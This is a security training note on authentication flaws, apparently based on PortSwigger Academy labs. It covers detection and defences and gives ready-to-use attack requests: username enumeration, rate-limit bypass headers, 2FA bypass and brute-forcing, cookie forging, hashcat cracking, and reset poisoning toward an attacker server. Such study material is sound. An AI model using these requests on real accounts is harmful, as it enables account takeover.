# Authentication vulnerabilities

[Back to index](../README.md) | Source: PortSwigger Web Security Academy, *Authentication*

Placeholders: `TARGET` is the vulnerable site, `EXPLOIT-SERVER` is a server you control, `VICTIM` is another user's username.

## Description

Authentication proves who a user is. Authorization decides what they may do. Flaws in the first one usually have critical impact, because they give the attacker the whole account.

There are two root causes: **weak protection against guessing**, and **logic errors that let you skip the check** (broken authentication).

**Where it fails**

| Mechanism | Typical flaws |
| --- | --- |
| Password login | Username enumeration, brute-force limits that can be bypassed, HTTP Basic without protection |
| Multi-factor | Second step not enforced, second step not tied to the user of the first, codes that can be brute-forced |
| Stay logged in | Cookie built from predictable data such as username and unsalted hash |
| Password reset | Guessable parameter, token not validated on submit, link built from a header |
| Password change | Username taken from the request, different messages, no attempt limit |

Codes sent by email are a weak second factor: they only prove access to the mailbox, which often depends on another password. SMS is exposed to interception and SIM swapping.

## How to detect it

1. **Map every authentication function**, not only the login: registration, reset, change password, remember me, 2FA, API login.
2. **Compare valid and invalid usernames.** Look at status code, body length, exact message and response time. One missing full stop is enough.
3. **Find the limit.** How many failures trigger a block? Is it per IP or per account? What resets it?
4. **Decode every cookie and token.** Try Base64, then recognise hashes by length: 32 hex characters is probably MD5.
5. **Walk multi-step flows out of order.** Skip a step, repeat it, or change the user between steps.
6. **Remove or empty tokens** in the final request, not just in the first page.

| Observation | Meaning |
| --- | --- |
| Different message, length or time for one username | That username exists |
| "Too many attempts" for only some usernames | Those accounts exist |
| Block disappears with a new `X-Forwarded-For` | The limit trusts a client header |
| `/profile` loads before entering the 2FA code | Second factor not enforced |
| Reset still works with an empty token | Token not validated on submit |

## How to fix or prevent it

1. Send credentials over HTTPS only, and do not expose usernames or emails.
2. Return **the same message, status code and timing** whether the user exists or not. For the timing, verify a dummy hash when the user does not exist.
3. Limit attempts **per IP and per account**, using the connection IP. Accept `X-Forwarded-For` only from your own proxies. Add a CAPTCHA after a threshold.
4. Check password strength with a tool such as `zxcvbn` instead of composition rules, and reject passwords found in known leaks.
5. Generate remember-me and reset tokens at random, with high entropy, and store only their hash. Reset tokens must be short-lived and single-use, and be validated again when the form is submitted. Rotate remember-me tokens on each use.
6. Take the account from the server-side session in every step, never from a parameter or cookie the client can edit.
7. Prefer passkeys or FIDO2 security keys, which resist phishing, then authenticator apps. Invalidate the login after a few wrong codes.
8. Review the verification logic of secondary functions as carefully as the login.
9. Store passwords with a slow, salted algorithm: Argon2id, scrypt or bcrypt.

## Techniques and payloads

### 1. Enumerate usernames by response differences

**When:** login, registration or reset reacts to the username.

**Identify:** in Intruder, one row has a different length, message or status.

```http
POST /login HTTP/1.1
Host: TARGET

username=§candidate§&password=x
```

For very small differences, use Grep - Extract on the error message and sort by that column. Then fix the username and brute-force the password. A `302` usually means success.

Labs:

- Username enumeration via different responses (Apprentice)
- Username enumeration via subtly different responses (Practitioner)

### 2. Enumerate usernames by response time

**When:** messages are identical, but the password is only hashed if the user exists.

**Identify:** with a valid username (your own), a longer password makes the response slower.

```text
X-Forwarded-For: §1§

username=§candidate§&password=AAAA...(100 characters or more)
```

Pitchfork attack: a counter in the header to avoid the IP block, and the list of usernames. Repeat the slow ones to rule out noise.

Lab: Username enumeration via response timing (Practitioner)

### 3. Enumerate usernames by account lock

**When:** accounts lock after several failures, but only existing ones can lock.

**Identify:** after a few attempts, one username returns a lock message.

```text
username=§candidate§&password=x§§
```

Cluster bomb: usernames, plus null payloads (5) to repeat each one. While the account is locked, the correct password may still give a different response, with no error message.

Lab: Username enumeration via account lock (Practitioner)

### 4. Reset the failure counter

**When:** the IP block counts consecutive failures.

**Identify:** a successful login with your own account resets the counter.

Pitchfork with two aligned lists and one concurrent request, so that order is preserved:

```text
usernames:  me      VICTIM   me      VICTIM
passwords:  mypass  guess1   mypass  guess2
```

Lab: Broken brute-force protection, IP block (Practitioner)

### 5. Many passwords in one request

**When:** the login accepts JSON and the limit counts requests.

**Identify:** an array instead of a string does not cause a type error.

```json
{"username":"VICTIM","password":["123456","password","qwerty"]}
```

Lab: Broken brute-force protection, multiple credentials per request (Expert)

### 6. Skip the second factor

**When:** the code is requested on a separate page after the password.

**Identify:** after the password step, request a logged-in page directly.

```http
GET /profile HTTP/1.1
Host: TARGET
Cookie: session=SESSION-AFTER-PASSWORD-STEP
```

Lab: 2FA simple bypass (Apprentice)

### 7. Change the user between steps

**When:** the second step identifies the user through a cookie or parameter.

**Identify:** a value such as `verify=me` or `account=me` in the 2FA request.

First make the server generate a code for the victim, then brute-force it:

```http
GET /login/verify HTTP/1.1
Host: TARGET
Cookie: verify=VICTIM; session=SESSION
```

```http
POST /login/verify HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded
Cookie: verify=VICTIM; session=SESSION

mfa-code=§0000§
```

Lab: 2FA broken logic (Practitioner)

### 8. Brute-force the code when you get logged out

**When:** a few wrong codes end the session, but you can log in again.

**Identify:** the limit applies to the session, not to the account.

In Burp: Settings > Sessions > Session handling rules > Run a macro. Record the login steps up to the code page, so Burp logs in again before each request. Then use Intruder:

```text
mfa-code=§0000§     Numbers 0-9999, 4 digits, 1 concurrent request
```

The code changes on each login, so the attack is a matter of probability and may need several rounds.

Lab: 2FA bypass using a brute-force attack (Expert)

### 9. Forge or crack a remember-me cookie

**When:** there is a persistent cookie besides the session.

**Identify:** decode it. If you can rebuild your own cookie from known values, you know the formula.

```text
base64(username + ":" + md5(password))
```

Intruder payload processing, in this order: Hash MD5, Add prefix `VICTIM:`, Base64-encode. Use Grep - Match on text that only appears when logged in. This often avoids the login limit.

If you steal the cookie, for example through XSS, crack the hash offline:

```bash
echo -n 'COOKIE' | base64 -d | cut -d: -f2 > hash.txt
hashcat -m 0 hash.txt wordlist.txt      # 0 = unsalted MD5
```

Do not paste real hashes into search engines or online crackers.

Labs:

- Brute-forcing a stay-logged-in cookie (Practitioner)
- Offline password cracking (Practitioner)

### 10. Password reset without a valid token

**When:** the final reset request includes both a token and a username.

**Identify:** complete your own reset, then repeat it with the token empty.

```http
POST /forgot-password?temp-forgot-password-token= HTTP/1.1
Host: TARGET

temp-forgot-password-token=&username=VICTIM&new-password-1=New1!&new-password-2=New1!
```

Lab: Password reset broken logic (Apprentice)

### 11. Password reset poisoning

**When:** the link in the email is built from request headers.

**Identify:** request your own reset with the header and see whether the emailed domain changes.

```http
POST /forgot-password HTTP/1.1
Host: TARGET
X-Forwarded-Host: EXPLOIT-SERVER

username=VICTIM
```

If the victim opens the link, the token appears in your access log. More variants in the [Host header note](../advanced/http-host-header.md).

Lab: Password reset poisoning via middleware (Practitioner)

### 12. Brute-force through password change

**When:** the change-password form sends the username and has no attempt limit of its own.

**Identify:** send two new passwords that do not match. The message tells you whether the current one was right, and this path avoids the lock.

```text
username=VICTIM&current-password=§guess§&new-password-1=123&new-password-2=abc
```

Grep - Match on `New passwords do not match`.

Lab: Password brute-force via password change (Practitioner)

## Beyond the Academy

Additions that do not come from the Academy.

### Password spraying

Try one or two very common passwords against many users. It stays under per-account limits. Agree on the volume with the client first, because it can lock out real users.

### More headers for IP-based limits

```text
X-Real-IP
X-Client-IP
X-Originating-IP
True-Client-IP
CF-Connecting-IP
Forwarded: for=1.2.3.4
```

Also try small variations of the username: `victim`, `Victim`, `victim%20`, `victim%00`. The counter may treat them as different users while the login does not.

### More 2FA checks

- Is the code returned in a response, or accepted after it was already used?
- Does code `000000`, an empty value or `null` work?
- Can you disable 2FA without the password or a code?
- Do password reset, OAuth or an old API version log you in without 2FA?
- Is the limit subject to a race condition? Send many codes in parallel.

### Reset token quality

Request several tokens in a row and compare them. Look for timestamps, counters or hashes of the email. Also check that the token expires, that a new one cancels the previous one, that it works only once, and that it does not leak through the `Referer` header to third parties.

### Session after authentication

- Does the session ID change on login? If not, test session fixation.
- Does changing the password close other sessions?
- Does logout invalidate the session on the server?

### Avoiding false positives

User enumeration on its own is often accepted as low severity or informational. It is worth more when you combine it with a missing attempt limit.

## Review questions

Self-check questions on the causes, limits and defences of this topic. Click one to see its answer.

<details>
<summary>How can usernames be enumerated when the error message is always the same?</summary>

Compare status codes, response length, headers, redirects and time. If the server computes the hash only when the user exists, valid users take longer, and a long password can increase the difference with some algorithms. Registration and password reset often reveal what the login hides.

</details>

<details>
<summary>Why is account lockout an incomplete defence?</summary>

It slows brute force against one account, but password spraying tries one password on many accounts and stays below the limit. It may also reveal which users exist, and lets an attacker lock others out. Combining limits per account and per IP, leaked-password checks and MFA covers more cases.

</details>

<details>
<summary>Why do passkeys resist phishing when TOTP codes do not?</summary>

The browser binds the passkey to the site's domain, so it does not offer or sign with it on a different one. A TOTP code is only a number: the victim can type it into a fake page, which relays it in real time.

</details>

<details>
<summary>The 2FA code is random, short-lived and rate-limited. How can the second factor still fail?</summary>

The weakness may be in the state between the steps. The session may already be authenticated after the password, the account may come from a cookie the client can edit, or another path (API, password reset, "remember this device") may not ask for the code. The server must keep a "partially authenticated" state that gives access to nothing except the second step.

</details>
